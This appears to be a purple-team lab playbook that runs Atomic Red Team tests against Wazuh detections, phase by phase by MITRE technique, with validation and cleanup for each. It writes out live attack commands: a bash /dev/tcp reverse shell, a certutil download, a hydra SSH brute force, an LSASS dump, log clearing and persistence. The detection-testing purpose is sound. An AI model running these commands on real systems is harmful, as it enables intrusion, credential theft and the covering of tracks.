# Atomic Red Team — TTP Simulation Playbook
# Run AFTER completing Phases 1–3 setup.
# Each phase must produce Wazuh alerts before proceeding to the next.
# Run validation script after completing all phases.

---

## Pre-Simulation Checklist

```
[ ] Wazuh Manager running: systemctl status wazuh-manager
[ ] Both agents Active: /var/ossec/bin/agent_control -l
[ ] OpenSearch healthy: curl -k https://10.0.0.20:9200/_cluster/health
[ ] Alert tail open on Manager:
      tail -f /var/ossec/logs/alerts/alerts.json | python3 -m json.tool
[ ] Attacker VM CANNOT reach internet (ping 8.8.8.8 should FAIL from Kali)
[ ] Snapshot all VMs BEFORE simulation (restore point if needed)
[ ] ART installed on Windows: Import-Module Invoke-AtomicRedTeam.psd1
[ ] ART atomics on Linux: ls /opt/atomic-red-team/atomics/
```

---

## PHASE A — Execution

### A1: T1059.001 — PowerShell Encoded Command

**Expected Rule:** 100002 (Level 12)  
**Expected Log:** Sysmon EID 1, CommandLine contains `-enc`

```powershell
# Windows Endpoint — Run as standard user (not admin)
# WHY standard user: Tests whether rule fires regardless of privilege level

# ART method (recommended)
Invoke-AtomicTest T1059.001 -TestNumbers 1 -Verbose

# Manual equivalent (if ART unavailable)
$payload = 'Write-Host "T1059.001 - Simulation Complete"'
$encoded = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($payload))
powershell.exe -enc $encoded

# Validate on Manager (run within 30 seconds):
grep '"id":"100002"' /var/ossec/logs/alerts/alerts.json | tail -1 | python3 -m json.tool

# Expected fields in alert:
# rule.id: "100002"
# rule.level: 12
# data.win.eventdata.commandLine: contains "-enc"
# rule.mitre.id: ["T1059.001", "T1027"]
```

**Cleanup:**
```powershell
# No persistent artifacts from this test
```

---

### A2: T1566.001 — Office Macro Spawning PowerShell (Manual)

**Expected Rule:** 100005 (Level 14)  
**Expected Log:** Sysmon EID 1, ParentImage=WINWORD.EXE, Image=powershell.exe

```
1. Open Microsoft Word
2. Alt+F11 → Insert → Module → paste the following VBA:

   Sub AutoOpen()
     Shell "powershell.exe -c ""Write-Host 'T1566 Simulation' > C:\Temp\t1566-sim.txt"""
   End Sub

3. File → Save As → .doc format (Legacy — required for AutoOpen macro)
4. Close and reopen the .doc file
5. Click "Enable Content" when prompted
```

```powershell
# Validate:
Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" `
  -FilterXPath "*[System[EventID=1] and EventData[Data[@Name='ParentImage'][contains(.,'WINWORD')]]]" `
  -MaxEvents 5 | Select-Object TimeCreated, Message | Format-List

# Then check Wazuh:
grep '"id":"100005"' /var/ossec/logs/alerts/alerts.json | tail -1 | python3 -m json.tool
```

**Cleanup:**
```powershell
Remove-Item C:\Temp\t1566-sim.txt -ErrorAction SilentlyContinue
# Delete the .doc file manually
```

---

## PHASE B — Persistence

### B1: T1053.005 — Scheduled Task

**Expected Rule:** 100003 (Level 11)  
**Expected Log:** Windows Security EID 4698

```powershell
# ART method
Invoke-AtomicTest T1053.005 -TestNumbers 1 -Verbose

# Manual equivalent
$Action  = New-ScheduledTaskAction -Execute "powershell.exe" `
           -Argument "-WindowStyle Hidden -c 'Write-Host Persistence'"
$Trigger = New-ScheduledTaskTrigger -AtStartup
Register-ScheduledTask -TaskName "WindowsUpdateHelper" `
  -Action $Action -Trigger $Trigger -Force

# Validate:
grep '"id":"100003"' /var/ossec/logs/alerts/alerts.json | tail -1 | python3 -m json.tool
# Check: data.win.eventdata.taskName contains "WindowsUpdateHelper"
```

**Cleanup:**
```powershell
Invoke-AtomicTest T1053.005 -TestNumbers 1 -Cleanup
Unregister-ScheduledTask -TaskName "WindowsUpdateHelper" -Confirm:$false -ErrorAction SilentlyContinue
```

---

### B2: T1547.001 — Registry Run Key

**Expected Rule:** Sysmon EID 13 (Sigma converted rule)  
**Expected Log:** Sysmon EID 13, TargetObject contains `CurrentVersion\Run`

```powershell
# ART method
Invoke-AtomicTest T1547.001 -TestNumbers 1 -Verbose

# Manual equivalent (HKCU — no admin required)
$Path = "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
Set-ItemProperty -Path $Path -Name "LabPersistenceTest" `
  -Value "powershell.exe -c 'Write-Host Persistence'"

# Validate:
Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" `
  -FilterXPath "*[System[EventID=13]]" -MaxEvents 10 |
  Where-Object { $_.Message -like "*CurrentVersion\Run*" } |
  Select-Object TimeCreated, Message | Format-List
```

**Cleanup:**
```powershell
Invoke-AtomicTest T1547.001 -TestNumbers 1 -Cleanup
Remove-ItemProperty -Path "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" `
  -Name "LabPersistenceTest" -ErrorAction SilentlyContinue
```

---

## PHASE C — Credential Access

### C1: T1003.001 — LSASS Memory Access (Safe PoC)

**Expected Rule:** 100001 (Level 14) — CRITICAL  
**Expected Log:** Sysmon EID 10, TargetImage=lsass.exe

> ⚠️ **Use ART test #2 (comsvcs.dll). Do NOT run actual Mimikatz.**  
> ART generates identical Sysmon EID 10 telemetry without extracting real credentials.

```powershell
# ART method — comsvcs.dll MiniDump (safe — no credential extraction)
Invoke-AtomicTest T1003.001 -TestNumbers 2 -Verbose

# Validate (should fire within 15 seconds):
tail -f /var/ossec/logs/alerts/alerts.json | \
  python3 -c "
import sys, json
for line in sys.stdin:
    try:
        a = json.loads(line.strip())
        if a.get('rule',{}).get('id') == '100001':
            print('ALERT FIRED:')
            print(f'  Source: {a[\"data\"][\"win\"][\"eventdata\"][\"sourceImage\"]}')
            print(f'  Mask:   {a[\"data\"][\"win\"][\"eventdata\"][\"grantedAccess\"]}')
            print(f'  Level:  {a[\"rule\"][\"level\"]}')
            break
    except: pass
"

# Also verify Active Response fired:
cat "C:\Program Files (x86)\ossec-agent\active-response\active-responses.log" | Select-String "LSASS\|100001"
```

**Cleanup:**
```powershell
Invoke-AtomicTest T1003.001 -TestNumbers 2 -Cleanup
Remove-Item C:\Windows\Temp\lsass.dmp -ErrorAction SilentlyContinue
```

---

### C2: T1110.001 — SSH Brute Force

**Expected Rule:** 100008 (Level 10)  
**Run From:** Kali Attacker VM (10.0.0.50)

```bash
# On Kali — limited threads to avoid flooding lab hardware
hydra -l root -P /usr/share/wordlists/rockyou.txt \
  -t 4 -f -V ssh://10.0.0.40

# Expected auth.log pattern on Linux endpoint:
# "Failed password for root from 10.0.0.50 port XXXXX ssh2" × 10 in 60s

# Validate on Manager:
watch -n2 'grep "100008" /var/ossec/logs/alerts/alerts.json | \
  tail -1 | python3 -m json.tool'

# Verify Active Response fired:
cat /var/ossec/logs/active-response.log | grep "10.0.0.50"
# Expected: "BLOCKED — iptables DROP rules added"

# Verify iptables block:
iptables -L INPUT | grep "10.0.0.50"
```

---

## PHASE D — Defense Evasion

### D1: T1070.001 — Windows Event Log Clearing

**Expected Rule:** Wazuh built-in 63103 (Windows Security EID 1102)

```powershell
# ART method
Invoke-AtomicTest T1070.001 -TestNumbers 1 -Verbose

# Manual equivalent
wevtutil cl Security
wevtutil cl System

# Verify EID 1102 generated (note: Security log is now empty — look at Wazuh):
grep "1102" /var/ossec/logs/alerts/alerts.json | tail -3 | python3 -m json.tool
```

> ⚠️ This actually clears the Security event log. The EID 1102 itself is sent to Wazuh BEFORE the log is cleared, so the alert still fires.

---

### D2: T1036.003 — Binary Masquerading

**Expected Rule:** Sigma converted rule (OriginalFileName mismatch)  
**Expected Log:** Sysmon EID 1, Image path does not match OriginalFileName

```powershell
# Copy cmd.exe to look like svchost in a user-writable location
Copy-Item C:\Windows\System32\cmd.exe -Destination C:\Users\Public\svchost.exe
C:\Users\Public\svchost.exe /c whoami

# Validate: Sysmon logs OriginalFileName = "Cmd.Exe" but Image = "C:\Users\Public\svchost.exe"
Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" `
  -FilterXPath "*[System[EventID=1] and EventData[Data[@Name='Image'][contains(.,'Public\svchost')]]]" `
  -MaxEvents 5 | Format-List
```

**Cleanup:**
```powershell
Remove-Item C:\Users\Public\svchost.exe -Force -ErrorAction SilentlyContinue
```

---

## PHASE E — C2 Simulation (Contained)

### E1: T1105 — Certutil Download

**Expected Rule:** 100004 (Level 13)  
**Prerequisite:** Python HTTP server on Kali

```bash
# On Kali VM — serve a test file
mkdir -p /tmp/c2-sim
echo "T1105_test_$(date +%s)" > /tmp/c2-sim/payload.txt
cd /tmp/c2-sim && python3 -m http.server 8080 &
```

```powershell
# On Windows Endpoint
certutil.exe -urlcache -split -f http://10.0.0.50:8080/payload.txt C:\Windows\Temp\payload.txt

# Validate:
grep '"id":"100004"' /var/ossec/logs/alerts/alerts.json | tail -1 | python3 -m json.tool
# Expected: commandLine contains "-urlcache" and destination IP 10.0.0.50
```

**Cleanup:**
```powershell
certutil.exe -urlcache -split -f http://10.0.0.50:8080/payload.txt delete
Remove-Item C:\Windows\Temp\payload.txt -ErrorAction SilentlyContinue
```

```bash
# On Kali:
kill %1  # Stop HTTP server
```

---

### E2: T1071.001 — Netcat Reverse Shell (Linux — Contained)

**Expected:** Auditd `exec_commands` key + outbound connection to port 4444

```bash
# On Kali — open listener
nc -lvnp 4444 &

# On Linux Endpoint (10.0.0.40)
bash -c 'bash -i >& /dev/tcp/10.0.0.50/4444 0>&1' &
SHELL_PID=$!

# Wait 5 seconds for alert, then IMMEDIATELY kill
sleep 5
kill $SHELL_PID 2>/dev/null

# On Kali: kill listener
kill %1 2>/dev/null

# Validate:
grep "exec_commands" /var/log/audit/audit.log | grep "bash" | tail -3
grep "audit_command" /var/ossec/logs/alerts/alerts.json | tail -3 | python3 -m json.tool
```

---

## PHASE F — Linux-Specific

### F1: T1003.008 — /etc/shadow Read

**Expected Rule:** 100006 (Level 14)

```bash
# Create unprivileged test user
useradd -m -s /bin/bash labtest 2>/dev/null || true

# Access shadow as non-root (will fail with EPERM — alert fires on ATTEMPT)
su - labtest -c "cat /etc/shadow" 2>/dev/null || true

# Validate (within 10 seconds):
grep "identity_files" /var/log/audit/audit.log | grep "shadow" | tail -3
grep '"id":"100006"' /var/ossec/logs/alerts/alerts.json | tail -1 | python3 -m json.tool
```

**Cleanup:**
```bash
userdel -r labtest 2>/dev/null || true
```

---

### F2: T1547.006 — Kernel Module Load (Benign)

**Expected Rule:** 100007 (Level 15) — CRITICAL

```bash
# Compile a harmless test module
cat > /tmp/lab_test_module.c << 'EOF'
#include <linux/module.h>
#include <linux/kernel.h>
MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("SOC Lab T1547.006 detection test - HARMLESS");
static int __init lab_init(void) {
    printk(KERN_INFO "SOC_LAB: T1547.006 test module loaded\n");
    return 0;
}
static void __exit lab_exit(void) {
    printk(KERN_INFO "SOC_LAB: T1547.006 test module unloaded\n");
}
module_init(lab_init);
module_exit(lab_exit);
EOF

cd /tmp
cat > Makefile << 'EOF'
obj-m += lab_test_module.o
all:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules
clean:
	make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
EOF

apt install -y linux-headers-$(uname -r) 2>/dev/null || true
make

# Load the module (triggers Auditd init_module syscall)
insmod lab_test_module.ko

# Validate IMMEDIATELY:
grep "kernel_module_load" /var/log/audit/audit.log | tail -3
grep '"id":"100007"' /var/ossec/logs/alerts/alerts.json | tail -1 | python3 -m json.tool
```

**Cleanup:**
```bash
rmmod lab_test_module 2>/dev/null || true
rm -f /tmp/lab_test_module.{c,ko,o,mod*} /tmp/Makefile /tmp/Module.symvers /tmp/modules.order
```

---

## Post-Simulation Validation

```bash
# Run on Wazuh Manager after completing all phases
chmod +x scripts/validate-coverage.sh
sudo ./scripts/validate-coverage.sh

# Check Active Response log for all containment actions
cat /var/ossec/logs/active-response.log

# Export all simulation alerts for incident report
grep -E '"id":"10000[0-9]"' /var/ossec/logs/alerts/alerts.json | \
  python3 -m json.tool > /tmp/simulation-alerts-export.json

echo "Simulation complete. Alerts exported to /tmp/simulation-alerts-export.json"
```

---

## Cleanup Verification

Run after all tests to confirm no artifacts remain:

```powershell
# Windows — check for leftover artifacts
Get-ScheduledTask | Where-Object TaskName -like "*Atomic*" | Unregister-ScheduledTask -Confirm:$false
Get-ScheduledTask | Where-Object TaskName -like "*WindowsUpdate*" | Unregister-ScheduledTask -Confirm:$false
Get-ItemProperty "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" | Select-Object *Atomic*, *Lab*, *Test*
Remove-Item C:\Windows\Temp\*.dmp -ErrorAction SilentlyContinue
Remove-Item C:\Users\Public\svchost.exe -ErrorAction SilentlyContinue
```

```bash
# Linux — check for leftover artifacts
lsmod | grep lab_test         # should return nothing
id labtest 2>/dev/null        # should return "no such user"
ls /tmp/*.ko 2>/dev/null      # should return nothing
iptables -L INPUT | grep DROP # review — remove any unwanted blocks
```
